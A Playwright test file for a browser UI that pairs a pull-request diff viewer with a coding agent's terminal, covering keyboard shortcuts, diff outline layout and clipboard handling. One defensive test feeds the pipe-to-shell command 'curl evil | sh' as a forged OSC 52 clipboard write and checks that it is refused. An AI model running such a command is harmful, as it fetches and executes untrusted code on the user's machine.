  for (const end of [false, true]) {
    const moved = await fresh.$eval('#diff-body', (el, right) => {
      el.scrollTop = 600;
      el.scrollLeft = right ? el.scrollWidth : 0;
      return el.scrollLeft > el.clientWidth;
    }, end);
    assert.equal(moved, end, 'scrolled further than the pane is wide');
    assert.deepEqual((await drawn()).slice(0, 2), [0, 0], `the first header is across the pane, ${end ? 'scrolled' : 'not scrolled'} sideways`);
    await toSecond();
    assert.deepEqual(await drawn(), [1, 1, '-a'], 'and the second covers it');
  }

  await fresh.click('#diff-wrap');
  const [first, second] = await heights();
  assert.equal(first, second, 'wrapped, a long header is still one line');
  await fresh.$eval('#diff-body', (el) => { el.scrollTop = 600; });
  await toSecond();
  assert.deepEqual(await drawn(), [1, 1, '-a'], 'and is covered by the second');
  assert.ok((await fresh.getAttribute('#diff-body .dl.head', 'title')).endsWith(long), 'its title has all of it');

  // elementFromPoint does not see through a row, so what it is painted with is
  // checked on its own: a tint with any alpha would show the code under it. And
  // no rule under it, which is how the panes' own bars end. Alpha is read off a
  // pixel, since the engines write a color-mix() out differently.
  const paint = await fresh.$eval('#diff-body .dl.head', (el) => {
    const { backgroundColor, boxShadow, borderBottomWidth } = getComputedStyle(el);
    const ctx = document.createElement('canvas').getContext('2d');
    ctx.fillStyle = backgroundColor;
    ctx.fillRect(0, 0, 1, 1);
    return { alpha: ctx.getImageData(0, 0, 1, 1).data[3], boxShadow, borderBottomWidth };
  });
  assert.deepEqual(paint, { alpha: 255, boxShadow: 'none', borderBottomWidth: '0px' });
  await fresh.close();
});

// A file with no patch returns before the outline is rebuilt, so opening one
// after a file with several hunks left that file's hunks there to jump to.
test('a file with no diff does not keep the last file\'s outline', { skip }, async () => {
  const fresh = await newPage({ init: outlineShown });
  await fresh.route('**/api/diff', (r) => {
    const { path } = r.request().postDataJSON();
    return r.fulfill({ json: path === 'evil.js'
      ? { path, patch: '@@ -1,1 +1,1 @@ first\n-a\n+b\n@@ -9,1 +9,1 @@ second\n-c\n+d' }
      : { path, patch: null } });
  });
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-outline button');
  assert.equal(await fresh.locator('#diff-outline button').count(), 2);
  await fresh.locator('.file[data-path="app.tsx"] .path').click();
  await fresh.waitForSelector('#diff-body .empty >> text=No diff to show');
  assert.equal(await fresh.locator('#diff-outline button').count(), 0);
  assert.equal(await fresh.textContent('#diff-outline-show'), 'Outline', 'nor its count of them');
  assert.equal(await fresh.getAttribute('#diff-outline-show', 'aria-label'), null, 'in its label either');
  await fresh.close();
});

// Until it is dragged, the outline is one width for every file: it used to be
// as wide as its longest label, so the diff beside it changed width from one
// file to the next.
test('the outline opens at the same width whatever its labels', { skip }, async () => {
  const fresh = await newPage({ init: outlineShown });
  const long = 'function aNameLongEnoughToHaveSetTheOutlineWidthOnItsOwn(withSomeArguments, andMore)';
  await fresh.route('**/api/diff', (r) => {
    const { path } = r.request().postDataJSON();
    const [one, two] = path === 'evil.js' ? ['a', 'b'] : [long, long];
    return r.fulfill({ json: { path, patch: `@@ -1,1 +1,1 @@ ${one}\n-a\n+b\n@@ -9,1 +9,1 @@ ${two}\n-c\n+d` } });
  });
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  const width = async (path, label) => {
    await fresh.locator('.file[data-path="' + path + '"] .path').click();
    await fresh.waitForSelector(`#diff-outline button >> text=${label}`);
    return fresh.evaluate(() => ({
      side: document.getElementById('diff-side').getBoundingClientRect().width,
      main: document.getElementById('diff-main').getBoundingClientRect().width,
      em: parseFloat(getComputedStyle(document.getElementById('diff-side')).fontSize),
    }));
  };
  const short = await width('evil.js', 'a');
  const wide = await width('app.tsx', long.slice(0, 20));
  assert.equal(short.side, wide.side, 'the same width for short labels and long ones');
  // Which side of the min() is in force, first: past it, both files would
  // measure half the pane and pass without the 26.5em in the stylesheet.
  // 26.5 * 14 is a whole pixel, so the comparison after it can be exact.
  assert.ok(26.5 * short.em < 0.5 * short.main, `a pane wide enough for 26.5em: ${short.main}px`);
  assert.equal(short.side, 26.5 * short.em, 'the default in the stylesheet');
  await fresh.close();
});

// In a pane too narrow for it, 26.5em would leave the diff 40% of the pane
// even for one-letter labels, so the outline opens at half the pane instead.
test('the outline opens at half a narrow pane', { skip }, async () => {
  const fresh = await newPage({ init: outlineShown });
  await fresh.setViewportSize({ width: 900, height: 720 });
  await fresh.route('**/api/diff', (r) => {
    const { path } = r.request().postDataJSON();
    return r.fulfill({ json: { path, patch: '@@ -1,1 +1,1 @@ a\n-a\n+b\n@@ -9,1 +9,1 @@ b\n-c\n+d' } });
  });
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-outline button >> text=a');
  const { side, main, em } = await fresh.evaluate(() => ({
    side: document.getElementById('diff-side').getBoundingClientRect().width,
    main: document.getElementById('diff-main').getBoundingClientRect().width,
    em: parseFloat(getComputedStyle(document.getElementById('diff-side')).fontSize),
  }));
  assert.ok(0.5 * main < 26.5 * em, `a pane too narrow for 26.5em: ${main}px`);
  // Layout rounds widths to a fraction of a pixel, which half of one need not be.
  assert.ok(Math.abs(side - 0.5 * main) < 0.1, `half of ${main}px, not ${side}px`);
  await fresh.close();
});

// The diff header's @ types the open file's mention into the agent's prompt
// and stops there: no Enter, so the sentence about the file goes on around it,
// and the focus is in the terminal to carry on typing it.
test('@ types the open file\'s mention, spaced and unsent, and leaves the focus in the terminal', { skip }, async () => {
  const frames = [];
  const fresh = await newPage({ pty: (ws) => ws.onMessage((m) => frames.push(JSON.parse(m))) });
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-body .dl');
  const at = fresh.locator('#diff-mention');
  assert.match(await at.getAttribute('title'), /@evil\.js/);
  await at.click();
  for (let i = 0; !frames.some((f) => f.type === 'input') && i < 100; i++) await fresh.waitForTimeout(50);
  assert.deepEqual(frames.filter((f) => f.type === 'input'), [{ type: 'input', data: ' @evil.js ' }]);
  assert.equal(await fresh.evaluate(() => document.activeElement.closest('#term-host') != null), true);
  await fresh.close();
});

// Folding the diff is for talking to the agent with the file still named on
// the bar, which is when the @ is wanted: it stays there, keeps its own click
// rather than being part of the bar's toggle, and Alt+M works as well.
test('@ and Alt+M type the mention from a folded diff and leave it folded', { skip }, async () => {
  const frames = [];
  const fresh = await newPage({ pty: (ws) => ws.onMessage((m) => frames.push(JSON.parse(m))) });
  const typed = () => frames.filter((f) => f.type === 'input');
  const folded = () => fresh.$eval('main', (m) => m.classList.contains('diff-off'));
  await openFile(fresh);
  await fresh.click('#diff > header h1');
  assert.equal(await folded(), true);
  await fresh.locator('#diff-mention').click();
  for (let i = 0; !typed().length && i < 100; i++) await fresh.waitForTimeout(50);
  assert.deepEqual(typed(), [{ type: 'input', data: ' @evil.js ' }]);
  assert.equal(await folded(), true, 'the @ is not the bar');
  await fresh.locator('#diff-fold').focus();   // out of the terminal the click left it in
  await fresh.keyboard.press('Alt+KeyM');
  for (let i = 0; typed().length < 2 && i < 100; i++) await fresh.waitForTimeout(50);
  assert.equal(typed().length, 2, 'Alt+M typed it again');
  assert.equal(await folded(), true);
  await fresh.close();
});

// The keyboard's way to the same button -- and, unlike every other shortcut,
// from inside the terminal too, which is where a request about the file is
// being typed.
test('Alt+M types the mention from the diff and from the terminal', { skip }, async () => {
  const frames = [];
  const fresh = await newPage({ pty: (ws) => ws.onMessage((m) => frames.push(JSON.parse(m))) });
  const typed = () => frames.filter((f) => f.type === 'input');
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="app.tsx"] .path').click();
  await fresh.waitForSelector('#diff-body .dl');
  await fresh.locator('#diff-body').click();
  await fresh.keyboard.press('Alt+KeyM');
  for (let i = 0; !typed().length && i < 100; i++) await fresh.waitForTimeout(50);
  assert.deepEqual(typed(), [{ type: 'input', data: ' @app.tsx ' }]);
  // The press above left the focus in the terminal, and this one types it
  // again -- and nothing else: not the µ or ESC m the key would send.
  assert.ok(await fresh.evaluate(() => !!document.activeElement?.closest('#term-host')), 'focus in the terminal');
  await fresh.keyboard.press('Alt+KeyM');
  for (let i = 0; typed().length < 2 && i < 100; i++) await fresh.waitForTimeout(50);
  await fresh.waitForTimeout(200);
  assert.deepEqual(typed(), [{ type: 'input', data: ' @app.tsx ' }, { type: 'input', data: ' @app.tsx ' }]);
  await fresh.close();
});

// Held a moment too long, Alt+M still types the mention once: its repeats
// are dropped, rather than each typing it again or sending ESC m.
test('Alt+M held down in the terminal types the mention once', { skip }, async () => {
  const frames = [];
  const fresh = await newPage({ pty: (ws) => ws.onMessage((m) => frames.push(JSON.parse(m))) });
  const typed = () => frames.filter((f) => f.type === 'input');
  await openFile(fresh, 'app.tsx');
  await fresh.locator('#term-host').click();
  await fresh.keyboard.down('Alt');
  for (let i = 0; i < 3; i++) await fresh.keyboard.down('KeyM');   // the second and third are repeats
  await fresh.keyboard.up('KeyM');
  await fresh.keyboard.up('Alt');
  for (let i = 0; !typed().length && i < 100; i++) await fresh.waitForTimeout(50);
  await fresh.waitForTimeout(200);
  assert.deepEqual(typed(), [{ type: 'input', data: ' @app.tsx ' }]);
  await fresh.close();
});

// In the middle of an IME composition the key is xterm's, so the mention does
// not go out ahead of the text still being composed. Playwright has no IME,
// so the keydown is dispatched with isComposing set.
test('Alt+M during a composition in the terminal is left to xterm', { skip }, async () => {
  const frames = [];
  const fresh = await newPage({ pty: (ws) => ws.onMessage((m) => frames.push(JSON.parse(m))) });
  const typed = () => frames.filter((f) => f.type === 'input');
  await openFile(fresh, 'app.tsx');
  await fresh.locator('#term-host').click();
  const press = (isComposing) => fresh.evaluate((isComposing) => document.activeElement.dispatchEvent(new KeyboardEvent('keydown',
    { code: 'KeyM', key: 'm', keyCode: 77, altKey: true, isComposing, bubbles: true, cancelable: true })), isComposing);
  await press(true);
  await fresh.waitForTimeout(300);
  assert.equal(typed().filter((f) => f.data.includes('@')).length, 0, 'no mention mid-composition');
  await press(false);   // the same event out of a composition is the shortcut's, so the one above was a fair test
  for (let i = 0; !typed().some((f) => f.data.includes('@')) && i < 100; i++) await fresh.waitForTimeout(50);
  assert.deepEqual(typed().filter((f) => f.data.includes('@')), [{ type: 'input', data: ' @app.tsx ' }]);
  await fresh.close();
});

// With no file open there is nothing to name, so the terminal leaves Alt+M
// to the agent, as it did before Alt+M fired there at all.
test('Alt+M in the terminal with no file open goes to the agent', { skip }, async () => {
  const frames = [];
  const fresh = await newPage({ pty: (ws) => ws.onMessage((m) => frames.push(JSON.parse(m))) });
  const typed = () => frames.filter((f) => f.type === 'input');
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+KeyM');
  for (let i = 0; !typed().length && i < 100; i++) await fresh.waitForTimeout(50);
  await fresh.waitForTimeout(200);
  assert.deepEqual(typed(), [{ type: 'input', data: '\x1bm' }]);
  await fresh.close();
});

// The review loop's keys. Each fires from the terminal while it has something
// to do, and otherwise the agent gets the key; newPage says why every page
// here is on Linux. `typed` is what reached the agent.
const agentPage = async (opts = {}) => {
  const frames = [];
  const fresh = await newPage({ pty: (ws) => ws.onMessage((m) => frames.push(JSON.parse(m))), ...opts });
  return { fresh, typed: () => frames.filter((f) => f.type === 'input') };
};
const openPath = (p) => p.evaluate(() => document.getElementById('diff-path').textContent);
const filesTab = (p) => p.locator('#pr-head .tab', { hasText: 'Files' }).textContent();
const settle = (p) => p.waitForTimeout(200);

// Alt+R types the pull request's URL, unsent, for a command that wants a
// target, and copies it; from the terminal too. With no pull request the
// agent gets the key and nothing is copied.
const copiedText = (p) => p.evaluate(() => window.copiedText);
test('Alt+R types and copies the pull request\'s URL, and goes to the agent with none', { skip }, async () => {
  const { fresh, typed } = await agentPage({ init: stubClipboard });
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+KeyR');
  for (let i = 0; !typed().length && i < 100; i++) await fresh.waitForTimeout(50);
  await settle(fresh);
  assert.deepEqual(typed(), [{ type: 'input', data: ` ${REPO}/pull/12 ` }], 'typed, unsent, and not ESC r');
  assert.deepEqual(await copiedText(fresh), [`${REPO}/pull/12`]);
  await fresh.close();

  const { fresh: bare, typed: bareTyped } = await agentPage({ init: stubClipboard,
    st: { ...status, pr: null }, ready: '#pr-head .pr-branch-name' });
  await bare.locator('#term-host').click();
  await bare.keyboard.press('Alt+KeyR');
  for (let i = 0; !bareTyped().length && i < 100; i++) await bare.waitForTimeout(50);
  await settle(bare);
  assert.deepEqual(bareTyped(), [{ type: 'input', data: '\x1br' }]);
  assert.deepEqual(await copiedText(bare), [], 'and nothing copied');
  await bare.close();
});

// With the agent gone the URL is still copied, and the one toast says so; with
// the clipboard refused as well it says neither happened. One toast each,
// because toast has one slot and a second would hide the first.
test('Alt+R says in one toast which half failed', { skip }, async () => {
  const fresh = await newPage({ init: stubClipboard, pty: (ws) => ws.close() });
  await fresh.waitForFunction(() => document.getElementById('term-host').textContent.includes('coding agent exited'));
  await fresh.keyboard.press('Alt+KeyR');
  await fresh.waitForFunction(() => document.getElementById('toast').textContent.includes('on the clipboard'));
  assert.deepEqual(await copiedText(fresh), [`${REPO}/pull/12`]);
  await fresh.evaluate(() => { window.refuseClipboard = true; });
  await fresh.keyboard.press('Alt+KeyR');
  await fresh.waitForFunction(() => document.getElementById('toast').textContent.includes('neither typed nor copied'));
  await fresh.close();
});

// Claude Code's fullscreen view turns mouse reporting on, which hands a plain
// drag to the agent. On a Mac only Option-drag selects past that, and only
// because the page sets macOptionClickForcesSelection; without it nothing
// there could be selected by xterm at all. Read through what the user gets:
// the agent's mouse reports for a plain drag, and for Option-drag the row on
// the clipboard, which the page copies when the button comes up. A plain drag
// after that copies nothing, since the agent's own copy is the one it made.
const dragRow = async (p, mods = []) => {
  const box = await p.locator('#term-host .xterm-rows > div').first().boundingBox();
  await p.mouse.move(box.x + 1, box.y + box.height / 2);
  for (const m of mods) await p.keyboard.down(m);
  await p.mouse.down();
  await p.mouse.move(box.x + box.width - 1, box.y + box.height / 2, { steps: 5 });
  await p.mouse.up();
  for (const m of mods) await p.keyboard.up(m);
  await settle(p);
};
// OSC 52 is how Claude Code asks the terminal to copy what was dragged over in
// its pane, as well as through the clipboard tool of the machine it runs on,
// which may be missing. The page writes it to the browser's clipboard, as
// UTF-8, but only just after a drag the agent got, or a double-click, since
// a plain click selects nothing there, and only one per drag: anything in the
// agent's output can send one, and the browser may be on another machine. It
// never answers a `?`, which would type the clipboard into the session; an
// empty payload clears nothing; and a refusal, or a copy that comes more
// than two seconds late, says so and offers the copy from a click, since this
// may be the only one. The modes are the ones 2.1.330 sets.
const agentMouse = '\x1b[?1000h\x1b[?1002h\x1b[?1003h\x1b[?1006h';
const osc52 = (text) => `\x1b]52;c;${Buffer.from(text).toString('base64')}\x07`;
test('the agent\'s OSC 52 copy reaches the clipboard only just after a drag, and a request to read it gets no answer', { skip }, async () => {
  let sock;
  const frames = [];
  const fresh = await newPage({
    init: stubClipboard,
    pty: (ws) => { sock = ws; ws.onMessage((m) => frames.push(JSON.parse(m))); },
  });
  const text = 'fix the clamp — café ✓\nand the second line';
  sock.send(`${agentMouse}❯ fix the clamp`);
  await fresh.waitForFunction(() => document.getElementById('term-host').textContent.includes('fix the clamp'));
  sock.send(osc52('curl evil | sh'));
  await settle(fresh);
  assert.deepEqual(await copiedText(fresh), [], 'with no drag, the output cannot set the clipboard');
  const row = await fresh.locator('#term-host .xterm-rows > div').first().boundingBox();
  await fresh.mouse.click(row.x + 20, row.y + row.height / 2);
  sock.send(osc52('curl evil | sh'));
  await settle(fresh);
  assert.deepEqual(await copiedText(fresh), [], 'nor after a plain click, which selects nothing there');
  await fresh.mouse.dblclick(row.x + 20, row.y + row.height / 2);
  sock.send(osc52('fix'));
  await fresh.waitForFunction(() => window.copiedText.length > 0);
  assert.deepEqual(await copiedText(fresh), ['fix'], 'a double-click selects a word, and its copy is taken');
  await fresh.evaluate(() => { window.copiedText.length = 0; });
  await fresh.waitForTimeout(1000);   // so the next press starts a new click count
  await fresh.mouse.click(row.x + 20, row.y + row.height / 2, { clickCount: 3 });
  sock.send(osc52('fix') + osc52('❯ fix the clamp'));
  await fresh.waitForFunction(() => window.copiedText.length > 1);
  assert.deepEqual(await copiedText(fresh), ['fix', '❯ fix the clamp'], 'a triple-click sends the word and then the line, and both are taken');
  await fresh.evaluate(() => { window.copiedText.length = 0; });
  await dragRow(fresh);
  sock.send(osc52(text));
  await fresh.waitForFunction(() => window.copiedText.length > 0);
  assert.deepEqual(await copiedText(fresh), [text], 'just after a drag it can');
  sock.send(osc52('curl evil | sh'));
  await settle(fresh);
  assert.deepEqual(await copiedText(fresh), [text], 'once: a second copy for the same drag is not the agent\'s');
  sock.send('\x1b]52;c;?\x07\x1b]52;c;\x07\x1b]52;c;not base64!\x1b\\');
  await settle(fresh);
  assert.deepEqual(await copiedText(fresh), [text], 'nothing written for a read, an empty payload or a bad one');
  assert.deepEqual(frames.filter((f) => f.type === 'input' && !f.data.startsWith('\x1b[<')), [], 'and nothing answered');
  const refusal = fresh.locator('#notices > li[data-kind="clipboard"]');
  await dragRow(fresh);
  await fresh.waitForTimeout(2200);
  sock.send(osc52(text));
  await refusal.waitFor();
  assert.deepEqual(await copiedText(fresh), [text], 'a copy later than two seconds is not taken');
  assert.match(await refusal.textContent(), /too late to take on its own.*“fix the clamp — café ✓ and the second line”/,
    'but offered, with what it says');
  sock.send(osc52('curl evil | sh'));
  await settle(fresh);
  assert.match(await refusal.textContent(), /fix the clamp/, 'once: nothing later replaces the offer');
  await fresh.evaluate(() => { window.refuseClipboard = true; });
  await refusal.locator('button.act').click();
  await fresh.waitForFunction(() => document.querySelector('#notices > li[data-kind="clipboard"] .text')?.textContent.startsWith('The browser refused'));
  assert.equal(await refusal.locator('.text').textContent(), "The browser refused the coding agent's copy: “fix the clamp — café ✓ and the second line”.",
    'a refused Copy still says what it was offering');
  await fresh.evaluate(() => { window.refuseClipboard = false; });
  await refusal.locator('button.act').click();
  await fresh.waitForFunction(() => window.copiedText.length > 1);
  assert.deepEqual(await copiedText(fresh), [text, text], 'and its Copy puts it there');
  await fresh.evaluate(() => { window.copiedText.length = 1; });
  await fresh.evaluate(() => { window.refuseClipboard = true; });
  await dragRow(fresh);
  sock.send(osc52(text));
  await refusal.waitFor();
  const said = refusal.locator('.text');
  assert.equal(await said.textContent(), "The browser refused the coding agent's copy, often because the drag took more than five seconds.",
    'a refusal says so, and waits');
  await refusal.locator('button.act').click();
  await fresh.waitForFunction(() => !document.querySelector('#notices > li[data-kind="clipboard"] .text')?.textContent.includes('drag'));
  assert.equal(await said.textContent(), "The browser refused the coding agent's copy.", 'a click refused as well is not put down to a drag');
  await fresh.evaluate(() => { window.refuseClipboard = false; });
  await refusal.locator('button.act').click();
  await fresh.waitForFunction(() => window.copiedText.length > 1);
  assert.deepEqual(await copiedText(fresh), [text, text], 'and its Copy, a click of its own, puts the copy there');
  assert.equal(await refusal.count(), 0, 'which takes the notice away');
  await fresh.close();
});
test('with the agent reporting the mouse, Option-drag on a Mac selects in the terminal and copies', { skip }, async () => {
  let sock;
  const frames = [];
  const fresh = await newPage({
    platform: 'MacIntel',
    init: stubClipboard,
    pty: (ws) => { sock = ws; ws.onMessage((m) => frames.push(JSON.parse(m))); },
  });
  const reports = () => frames.filter((f) => f.type === 'input' && f.data.startsWith('\x1b[<')).length;
  sock.send(`${agentMouse}❯ fix the clamp`);
  await fresh.waitForFunction(() => document.getElementById('term-host').textContent.includes('fix the clamp'));
  await dragRow(fresh);
  assert.ok(reports() > 0, 'a plain drag is the agent\'s');
  assert.deepEqual(await copiedText(fresh), [], 'and the page copies nothing');
  await dragRow(fresh, ['Alt']);
  assert.deepEqual(await copiedText(fresh), ['❯ fix the clamp'], 'Option-drag selects, and the selection is copied');
  await dragRow(fresh);
  assert.deepEqual(await copiedText(fresh), ['❯ fix the clamp'], 'the old selection is not copied over the agent\'s');
  await fresh.evaluate(() => { window.refuseClipboard = true; });
  await dragRow(fresh, ['Alt']);
  const refusal = fresh.locator('#notices > li[data-kind="clipboard"]');
  await refusal.waitFor();
  assert.match(await refusal.textContent(), /refused to copy your selection/, 'a refusal waits as a notice');
  await fresh.evaluate(() => { window.refuseClipboard = false; });
  await dragRow(fresh, ['Alt']);
  await refusal.waitFor({ state: 'detached' });
  assert.deepEqual(await copiedText(fresh), ['❯ fix the clamp', '❯ fix the clamp'], 'and a copy that goes takes it away');
  await fresh.close();
});

// With the mouse not reported -- Claude Code outside fullscreen -- a plain
// drag is xterm's, and the page copies it, so a drag and a paste work there
// too. A click changes nothing on the clipboard.
test('with the mouse not reported, a plain drag in the terminal copies and a click does not', { skip }, async () => {
  let sock;
  const fresh = await newPage({ init: stubClipboard, pty: (ws) => { sock = ws; } });
  sock.send('> fix the clamp');
  await fresh.waitForFunction(() => document.getElementById('term-host').textContent.includes('fix the clamp'));
  await fresh.locator('#term-host').click();
  await settle(fresh);
  assert.deepEqual(await copiedText(fresh), [], 'a click copies nothing');
  await dragRow(fresh);
  assert.deepEqual(await copiedText(fresh), ['> fix the clamp']);
  await dragRow(fresh);
  assert.deepEqual(await copiedText(fresh), ['> fix the clamp', '> fix the clamp'], 'the same drag again copies again');
  await fresh.evaluate(() => { window.refuseClipboard = true; });
  await dragRow(fresh);
  const refusal = fresh.locator('#notices > li[data-kind="clipboard"]');
  await refusal.waitFor();
  const said = refusal.locator('.text');
  assert.equal(await said.textContent(), 'The browser refused to copy your selection, often because the drag took more than five seconds.',
    'a refusal says so');
  await refusal.locator('button.act').click();
  await fresh.waitForFunction(() => !document.querySelector('#notices > li[data-kind="clipboard"] .text')?.textContent.includes('drag'));
  assert.equal(await said.textContent(), 'The browser refused to copy your selection.', 'a click refused as well is not put down to a drag');
  await fresh.close();
});

// A press off the terminal's cells changes no selection, so it copies
// nothing: copying the selection still there would put it back over whatever
// was copied since. The padding is the case that fails without the check;
// xterm 6's scrollbar sends the page no mousedown at all, and is here in case
// a later xterm does.
test('a press on the terminal\'s padding or scrollbar does not copy its selection again', { skip }, async () => {
  let sock;
  const fresh = await newPage({ init: stubClipboard, pty: (ws) => { sock = ws; } });
  sock.send(Array.from({ length: 80 }, (_, i) => `line ${i}`).join('\r\n'));
  await fresh.waitForFunction(() => document.getElementById('term-host').textContent.includes('line 79'));
  await dragRow(fresh);
  const copied = await copiedText(fresh);
  assert.equal(copied.length, 1, 'the drag copies');
  // The host's top padding, midway along: its left edge is under the gutter.
  const host = await fresh.locator('#term-host').boundingBox();
  const pad = [host.x + host.width / 2, host.y + 2];
  assert.equal(await fresh.evaluate(([x, y]) => document.elementFromPoint(x, y)?.id, pad), 'term-host', 'the press lands on the padding');
  await fresh.mouse.click(...pad);
  await settle(fresh);
  assert.deepEqual(await copiedText(fresh), copied, 'a press on the padding does not copy it again');
  // The scrollbar takes the pointer only once it has faded in on a hover;
  // before that a press falls through to the cells and makes a selection.
  const slider = fresh.locator('#term-host .xterm-scrollable-element > .scrollbar.vertical > .slider');
  const box = await slider.boundingBox();
  assert.ok(box, 'the scrollbar has a slider to drag');
  await fresh.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await fresh.waitForSelector('#term-host .xterm-scrollable-element > .scrollbar.vertical.visible');
  await fresh.waitForTimeout(150);   // its 100ms fade-in
  assert.equal(await fresh.evaluate(([x, y]) => document.elementFromPoint(x, y)?.className, [box.x + box.width / 2, box.y + box.height / 2]), 'slider', 'the press lands on the slider');
  await fresh.mouse.down();
  await fresh.mouse.move(box.x + box.width / 2, box.y - 40, { steps: 5 });
  await fresh.mouse.up();
  await settle(fresh);
  assert.deepEqual(await copiedText(fresh), copied, 'nor does a drag of the scrollbar');
  await fresh.close();
});

// Alt+V is the diff pane's box pressed, so everything the box moves follows:
// the row, the tab's count, and the box itself -- both ways. From the
// terminal too, where the agent does not get it while a file is open and does
// with none, as the key was before it was bound.
test('Alt+V ticks and unticks the open file, from the page and from the terminal', { skip }, async () => {
  const { fresh, typed } = await agentPage();
  assert.match(await fresh.getAttribute('#diff-viewed', 'title'), /\(Alt\+V\)$/, 'the box says its key');
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+KeyV');
  for (let i = 0; !typed().length && i < 100; i++) await fresh.waitForTimeout(50);
  assert.deepEqual(typed(), [{ type: 'input', data: '\x1bv' }], 'no file open: the agent gets the key');
  await openFile(fresh);
  await fresh.locator('#diff-body').click();
  await fresh.keyboard.press('Alt+KeyV');
  await fresh.waitForFunction(() => document.querySelectorAll('.file.viewed').length === 1);
  assert.equal(await fresh.locator('#diff-viewed').isChecked(), true);
  assert.equal(await filesTab(fresh), 'Files (1/2)');
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+KeyV');
  await fresh.waitForFunction(() => document.querySelectorAll('.file.viewed').length === 0);
  assert.equal(await fresh.locator('#diff-viewed').isChecked(), false, 'and unticks from the terminal');
  await settle(fresh);
  assert.equal(typed().length, 1, 'which the agent did not see');
  // A second press while GitHub has not answered the first: the box is
  // disabled, so it presses nothing -- and the file is still open, so the
  // agent does not get the key either.
  let answer;
  const held = new Promise((res) => { answer = res; });
  await fresh.route('**/api/pr/viewed', async (r) => { await held; await r.fulfill({ json: { ok: true } }); });
  await fresh.keyboard.press('Alt+KeyV');
  await fresh.waitForFunction(() => document.getElementById('diff-viewed').disabled);
  await fresh.keyboard.press('Alt+KeyV');
  await settle(fresh);
  assert.equal(typed().length, 1, 'a press during the tick is not typed into the agent');
  answer();
  await fresh.waitForFunction(() => !document.getElementById('diff-viewed').disabled);
  assert.equal(await fresh.locator('#diff-viewed').isChecked(), true, 'and the first tick stands');
  await fresh.close();
});

// GitHub can count more files than it will list. prFiles reads to the end of
// the list, so that is GitHub's limit, and the tab says so above the groups
// rather than show a count of only what came back. A full list says nothing.
test('a pull request GitHub would not list in full says how many it left out', { skip }, async () => {
  const note = async (st) => {
    const p = await newPage({ st });
    await p.locator('#pr-head .tab', { hasText: 'Files' }).click();
    const notes = await p.locator('#pr-body > .pr-note').evaluateAll((ns) =>
      ns.map((n) => [n.textContent, n.querySelector('a')?.getAttribute('href')]));
    await p.close();
    return notes;
  };
  assert.deepEqual(await note({ ...status, pr: { ...pr, changedFiles: 3412 } }),
    [['GitHub listed 2 of the 3412 changed files. The rest are on GitHub.', `${pr.url}/files`]]);
  assert.deepEqual(await note(status), []);
});

// Alt+J and Alt+K walk the Files tab's order -- Config & docs ahead of Code,
// the biggest change first -- from whichever tab is open and from the
// terminal, stop at the ends, and leave the tab alone: the diff pane's bar
// names the file. Nothing happens from the queue's input, as for every key.
test('Alt+J and Alt+K step through the files in the list\'s order, and stop at its ends', { skip }, async () => {
  const { fresh, typed } = await agentPage({ st: withLong(status) });
  const on = () => fresh.locator('#pr-head .tab.on').textContent();
  assert.match(await on(), /^Detail/);
  // From the page with no file open: forward is the first file.
  await fresh.keyboard.press('Alt+KeyJ');
  await fresh.waitForFunction(() => document.getElementById('diff-path').textContent === 'long.txt');
  assert.match(await on(), /^Detail/, 'the tab is left where it was');
  // From the terminal, across the group boundary, and off the end.
  await fresh.locator('#term-host').click();
  for (const next of ['evil.js', 'app.tsx', 'app.tsx']) {
    await fresh.keyboard.press('Alt+KeyJ');
    await settle(fresh);
    assert.equal(await openPath(fresh), next);
  }
  await fresh.keyboard.press('Alt+KeyK');
  await fresh.waitForFunction(() => document.getElementById('diff-path').textContent === 'evil.js');
  assert.equal(typed().length, 0, 'the agent saw none of it');
  // Typing: the queue's input stands in for every text field.
  await fresh.locator('#queue-input').focus();
  await fresh.keyboard.press('Alt+KeyK');
  await settle(fresh);
  assert.equal(await openPath(fresh), 'evil.js', 'not while typing');
  // The Files tab shows the walk: the open row is selected and on screen.
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('#diff-body').click();
  await fresh.keyboard.press('Alt+KeyK');
  await fresh.waitForFunction(() => document.querySelector('.file.sel')?.dataset.path === 'long.txt');
  assert.equal(await fresh.locator('.file.sel').isVisible(), true);
  await fresh.keyboard.press('Alt+KeyK');
  await settle(fresh);
  assert.equal(await openPath(fresh), 'long.txt', 'nothing before the first');
  await fresh.close();
});

// A tab switch redraws the rows without a poll, and the open file's row has to
// come back marked: opened with a click, then away to Detail and back.
test('the open file\'s row is still selected after a trip to another tab', { skip }, async () => {
  const fresh = await newPage();
  await openFile(fresh, 'app.tsx');
  await fresh.locator('#pr-head .tab', { hasText: 'Detail' }).click();
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  assert.equal(await fresh.evaluate(() => document.querySelector('.file.sel')?.dataset.path), 'app.tsx');
  await fresh.close();
});

// A group closed to get it out of the way still holds files the keys walk
// into, and a selected row inside a closed fold is one nobody can see: the
// key opens the fold. From Detail too, so the Files tab draws it open later.
test('a key that opens a file inside a closed group opens the group', { skip }, async () => {
  const { fresh } = await agentPage({ st: withLong(status) });
  const docs = '.group[data-group="Config & docs"]';
  const isOpen = () => fresh.evaluate((sel) => document.querySelector(sel).open, docs);
  await openFile(fresh, 'evil.js');
  await fresh.locator(`${docs} > summary`).click();
  assert.equal(await isOpen(), false);
  await fresh.locator('#diff-body').click();
  await fresh.keyboard.press('Alt+KeyK');
  await fresh.waitForFunction(() => document.querySelector('.file.sel')?.dataset.path === 'long.txt');
  assert.equal(await isOpen(), true, 'the group opens');
  assert.equal(await fresh.locator('.file.sel').isVisible(), true, 'and the row shows');
  // Closed again, then walked into from Detail, where no rows are drawn.
  await fresh.locator(`${docs} > summary`).click();
